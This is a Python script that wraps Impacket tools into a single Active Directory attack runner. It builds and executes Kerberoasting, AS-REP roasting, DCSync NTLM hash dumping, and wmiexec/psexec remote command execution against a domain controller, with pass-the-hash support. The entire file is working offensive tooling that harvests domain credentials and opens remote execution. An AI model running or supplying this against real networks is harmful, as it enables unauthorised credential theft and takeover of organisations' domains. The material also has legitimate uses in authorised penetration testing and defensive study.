#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ad_attack.py — AD 攻击脚本编排（impacket）：Kerberoasting / AS-REP / DCSync / wmiexec / psexec"""
import argparse
import json
import shutil
import subprocess
import sys


def build_commands(a):
    dc = a.dc or "10.0.0.10"
    dom = a.domain or "CORP.LOCAL"
    user = a.user or "user"
    auth = (["-hashes", a.hashes] if a.hashes else ["-password", a.password or "PASS"])
    base = [user, ":" + (a.password if not a.hashes else a.hashes), "-dc-ip", dc, "-target-ip", dc]
    if a.hashes:
        auth_s = auth
    else:
        auth_s = ["-password", a.password or "PASS"]
    cmds = {}
    if a.mode in ("all", "kerberoast"):
        cmds["kerberoast"] = ["GetUserSPNs.py", dom + "/" + user, "-dc-ip", dc] + auth_s + ["-request"]
    if a.mode in ("all", "asreproast"):
        cmds["asreproast"] = ["GetNPUsers.py", dom + "/", "-dc-ip", dc, "-usersfile", "users.txt", "-no-pass"] + (["-request"] if True else [])
    if a.mode in ("all", "dcsync"):
        cmds["dcsync"] = ["secretsdump.py", dom + "/" + user + "@" + dc] + (["-hashes", a.hashes] if a.hashes else ["-password", a.password or "PASS"]) + ["-just-dc-ntlm"]
    if a.mode in ("all", "wmiexec"):
        cmds["wmiexec"] = ["wmiexec.py", dom + "/" + user + "@" + dc] + (["-hashes", a.hashes] if a.hashes else ["-password", a.password or "PASS"])
    if a.mode in ("all", "psexec"):
        cmds["psexec"] = ["psexec.py", dom + "/" + user + "@" + dc] + (["-hashes", a.hashes] if a.hashes else ["-password", a.password or "PASS"])
    return cmds


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dc", default="")
    ap.add_argument("--domain", default="")
    ap.add_argument("--user", default="")
    ap.add_argument("--password", default="")
    ap.add_argument("--hashes", default="", help="LM:NT 或 :NT")
    ap.add_argument("--mode", default="all", choices=["all", "kerberoast", "asreproast", "dcsync", "wmiexec", "psexec"])
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    cmds = build_commands(a)
    out = {"mode": a.mode, "commands": {" ".join(k.split(".")) if False else k: " ".join(c) for k, c in cmds.items()}, "dryRun": bool(a.dry_run), "results": {}}
    if not a.dry_run:
        for k, c in cmds.items():
            if not shutil.which(c[0]):
                out["results"][k] = {"error": "tool not found: " + c[0], "install": "pip install impacket"}
                continue
            try:
                r = subprocess.run(c, capture_output=True, text=True, timeout=180)
                out["results"][k] = {"exit": r.returncode, "stdout": (r.stdout or "")[-1500:], "stderr": (r.stderr or "")[-800:]}
            except Exception as e:
                out["results"][k] = {"error": str(e)}
    if a.json:
        print(json.dumps(out, ensure_ascii=False, indent=2))
    else:
        print("AD-ATTACK mode=" + a.mode)
        for k, c in out["commands"].items():
            print("  # " + k + "\n  " + c)
        if out["results"]:
            print(json.dumps(out["results"], ensure_ascii=False)[:800])


if __name__ == "__main__":
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    main()
